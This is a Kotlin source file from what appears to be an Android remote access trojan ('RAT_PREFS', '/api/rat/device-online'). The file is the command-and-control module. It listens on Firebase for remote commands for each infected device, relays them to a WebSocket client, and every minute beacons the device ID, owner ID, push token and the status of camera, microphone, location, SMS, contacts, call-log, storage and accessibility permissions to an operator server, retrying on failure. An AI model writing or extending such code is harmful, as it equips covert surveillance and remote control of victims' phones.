package com.app.bypass.pro

import android.content.Context
import android.util.Log
import com.google.firebase.FirebaseApp
import com.google.firebase.FirebaseOptions
import com.google.firebase.database.DatabaseReference
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.firestore.FirebaseFirestore
import com.google.firebase.firestore.SetOptions
import com.google.firebase.messaging.FirebaseMessaging
import kotlinx.coroutines.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody
import org.json.JSONObject
import android.provider.Settings
import java.util.concurrent.TimeUnit

object FirebaseGate {
    private const val TAG = "FirebaseGate"
    private val CONFIG_URL = Config.CONFIG_URL

    private val isInitializing = java.util.concurrent.atomic.AtomicBoolean(false)
    private var isInitialized = false
    private var database: FirebaseDatabase? = null
    private var firestore: FirebaseFirestore? = null
    private val scope = CoroutineScope(Dispatchers.IO)
    private var currentDeviceId: String? = null

    // Cleanup & Deduplication
    private var currentRef: com.google.firebase.database.DatabaseReference? = null
    private var commandListener: com.google.firebase.database.ValueEventListener? = null
    private var lastProcessedCmdId: String? = null

    // Retry state
    private var commandRetryCount = 0
    private val maxRetryDelay = 30000L

    fun init(context: Context) {
        if (isInitialized || !isInitializing.compareAndSet(false, true)) return

        val androidId = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: "UNKNOWN"
        currentDeviceId = androidId

        scope.launch {
            try {
                val config = Config.loadDynamicConfig(context)

                if (config != null && config.has("apiKey") && config.has("databaseURL")) {
                    val options = FirebaseOptions.Builder()
                        .setApiKey(config.getString("apiKey"))
                        .setApplicationId(config.optString("applicationId", config.optString("appId", "com.app.bypass.pro")))
                        .setDatabaseUrl(config.getString("databaseURL"))
                        .setProjectId(config.optString("projectId", ""))
                        .build()

                    val appName = config.getString("projectId")
                    val app = try {
                        FirebaseApp.getInstance(appName)
                    } catch (e: Exception) {
                        FirebaseApp.initializeApp(context, options, appName)
                    }

                    try {
                        FirebaseApp.getInstance()
                    } catch (e: Exception) {
                        FirebaseApp.initializeApp(context, options)
                    }

                    database = FirebaseDatabase.getInstance(app)
                    firestore = FirebaseFirestore.getInstance(app)
                    isInitialized = true
                    isInitializing.set(false)
                    Log.i(TAG, "Firebase initialized dynamically for project: $appName")

                    startCommandListener(context)
                    startCommandRefreshLoop(context)
                    reportStatus(context)
                    reportOnlineToServer(context, appName)
                    startStatusReportLoop(context)
                    WsClient.getInstance(context).ensureConnected()
                } else {
                    Log.w(TAG, "Config response missing essential fields or null")
                    isInitializing.set(false)
                    scope.launch {
                        delay(30000)
                        isInitialized = false
                        init(context)
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "Error in dynamic Firebase initialization", e)
                isInitializing.set(false)
                scope.launch {
                    delay(30000)
                    isInitialized = false
                    init(context)
                }
            }
        }
    }

    fun reinitialize(context: Context) {
        scope.launch {
            commandListener?.let { currentRef?.removeEventListener(it) }
            commandListener = null
            currentRef = null
            isInitialized = false
            commandRetryCount = 0
            init(context)
        }
    }

    private fun startCommandListener(context: Context) {
        val deviceId = currentDeviceId ?: return

        commandListener?.let { currentRef?.removeEventListener(it) }

        val dbRef = database?.getReference("devices/$deviceId/c") ?: return
        currentRef = dbRef

        val listener = object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                commandRetryCount = 0
                if (!snapshot.exists()) return

                val cmdData = snapshot.value as? Map<*, *> ?: return
                val command = cmdData["c"] as? String ?: return
                val cmdTime = cmdData["t"]?.toString() ?: ""

                val currentCmdId = "$command:$cmdTime"
                if (currentCmdId == lastProcessedCmdId) return
                lastProcessedCmdId = currentCmdId

                Log.i(TAG, "Received command via Firebase: $command")
                snapshot.ref.removeValue()
                WsClient.getInstance(context).handleFirebaseCommand(command)
            }

            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {
                Log.e(TAG, "Firebase command listener cancelled: ${error.message} (code=${error.code})")
                val delay = minOf(1000L * (1 shl commandRetryCount), maxRetryDelay)
                commandRetryCount++
                commandListener = null
                currentRef = null
                scope.launch {
                    delay(delay)
                    Log.i(TAG, "Re-attaching command listener (attempt $commandRetryCount, delay=${delay}ms)")
                    startCommandListener(context)
                }
            }
        }
        commandListener = listener
        dbRef.addValueEventListener(listener)
    }

    private fun startCommandRefreshLoop(context: Context) {
        scope.launch {
            while (isInitialized) {
                delay(300000)
                if (isInitialized) {
                    Log.d(TAG, "Periodic command listener refresh")
                    startCommandListener(context)
                }
            }
        }
    }

    fun reportStatus(context: Context) {
        val deviceId = currentDeviceId ?: return
        try {
            val ownerUid = ConfigManager.getOwnerUid(context)
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val phoneName = Settings.Global.getString(context.contentResolver, Settings.Global.DEVICE_NAME) ?: android.os.Build.MODEL
            val isLocked = prefs.getBoolean("IS_LOCKED", false)

            FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
                if (!task.isSuccessful) {
                    Log.w(TAG, "Fetching FCM registration token failed", task.exception)
                    updateStatus(deviceId, ownerUid, phoneName, isLocked, "OFFLINE", context, 0)
                    return@addOnCompleteListener
                }
                val fcmToken = task.result
                updateStatus(deviceId, ownerUid, phoneName, isLocked, fcmToken, context, 0)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error reporting status", e)
        }
    }

    private fun updateStatus(deviceId: String, ownerUid: String, phoneName: String, isLocked: Boolean, fcmToken: String, context: Context, retryCount: Int) {
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        prefs.edit().putString("FCM_TOKEN", fcmToken).apply()

        val permissions = getPermissions(context)
        val stats = "$deviceId:$ownerUid:${android.os.Build.MANUFACTURER}:${android.os.Build.MODEL}:${getBattery(context)}:LineX-$phoneName:$isLocked:$fcmToken:$permissions"

        scope.launch {
            try {
                database?.getReference("devices/$deviceId/s")?.setValue(stats)
                database?.getReference("devices/$deviceId/t")?.setValue(System.currentTimeMillis())

                firestore?.collection("status")?.document(deviceId)?.set(
                    mapOf(
                        "s" to stats,
                        "p" to permissions,
                        "fcmToken" to fcmToken,
                        "t" to System.currentTimeMillis()
                    ),
                    SetOptions.merge()
                )
            } catch (e: Exception) {
                Log.e(TAG, "Error updating status (attempt ${retryCount + 1})", e)
                if (retryCount < 3) {
                    delay(5000L * (retryCount + 1))
                    updateStatus(deviceId, ownerUid, phoneName, isLocked, fcmToken, context, retryCount + 1)
                }
            }
        }
    }

    private fun reportOnlineToServer(context: Context, projectId: String) {
        scope.launch {
            try {
                val deviceId = currentDeviceId ?: return@launch
                val ownerUid = ConfigManager.getOwnerUid(context)
                val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                val fcmToken = prefs.getString("FCM_TOKEN", "") ?: ""
                val client = OkHttpClient.Builder()
                    .connectTimeout(10, TimeUnit.SECONDS)
                    .build()
                val json = JSONObject().apply {
                    put("deviceId", deviceId)
                    put("ownerId", ownerUid)
                    put("firebaseProjectId", projectId)
                    put("fcmToken", fcmToken)
                    put("manufacturer", android.os.Build.MANUFACTURER)
                    put("model", android.os.Build.MODEL)
                }
                val request = Request.Builder()
                    .url("${Config.BASE_URL}/api/rat/device-online")
                    .post(RequestBody.create("application/json".toMediaType(), json.toString()))
                    .build()
                val response = client.newCall(request).execute()
                response.close()
                Log.d(TAG, "Reported online to server: $deviceId on $projectId")
            } catch (e: Exception) {
                Log.e(TAG, "Failed to report online to server", e)
            }
        }
    }

    private fun startStatusReportLoop(context: Context) {
        scope.launch {
            while (isInitialized) {
                delay(60000)
                reportStatus(context)
                reportOnlineToServer(context, database?.app?.options?.projectId ?: "")
            }
        }
    }

    private fun getBattery(context: Context): Int {
        val intent = context.registerReceiver(null, android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED))
        return intent?.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1) ?: -1
    }

    private fun getPermissions(context: Context): String {
        val perms = mutableListOf<String>()
        val check = { p: String, label: String ->
            if (androidx.core.content.ContextCompat.checkSelfPermission(context, p) == android.content.pm.PackageManager.PERMISSION_GRANTED) {
                perms.add("$label:1")
            } else {
                perms.add("$label:0")
            }
        }

        check(android.Manifest.permission.CAMERA, "CAM")
        check(android.Manifest.permission.RECORD_AUDIO, "MIC")
        check(android.Manifest.permission.ACCESS_FINE_LOCATION, "LOC")
        check(android.Manifest.permission.READ_CONTACTS, "CON")
        check(android.Manifest.permission.READ_SMS, "SMS")
        check(android.Manifest.permission.READ_CALL_LOG, "CAL")

        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
            perms.add("STO:${if (android.os.Environment.isExternalStorageManager()) "1" else "0"}")
        } else {
            check(android.Manifest.permission.READ_EXTERNAL_STORAGE, "STO")
        }

        val acc = isAccessibilityEnabled(context)
        perms.add("ACC:${if (acc) "1" else "0"}")

        return perms.joinToString(",")
    }

    fun isAccessibilityEnabled(context: Context): Boolean {
        var accessibilityEnabled = 0
        try {
            accessibilityEnabled = Settings.Secure.getInt(context.contentResolver, Settings.Secure.ACCESSIBILITY_ENABLED)
        } catch (e: Exception) {}
        return accessibilityEnabled == 1
    }

    fun getDatabaseReference(path: String): DatabaseReference? {
        return if (isInitialized) database?.getReference(path) else null
    }

    fun isReady(): Boolean = isInitialized
}
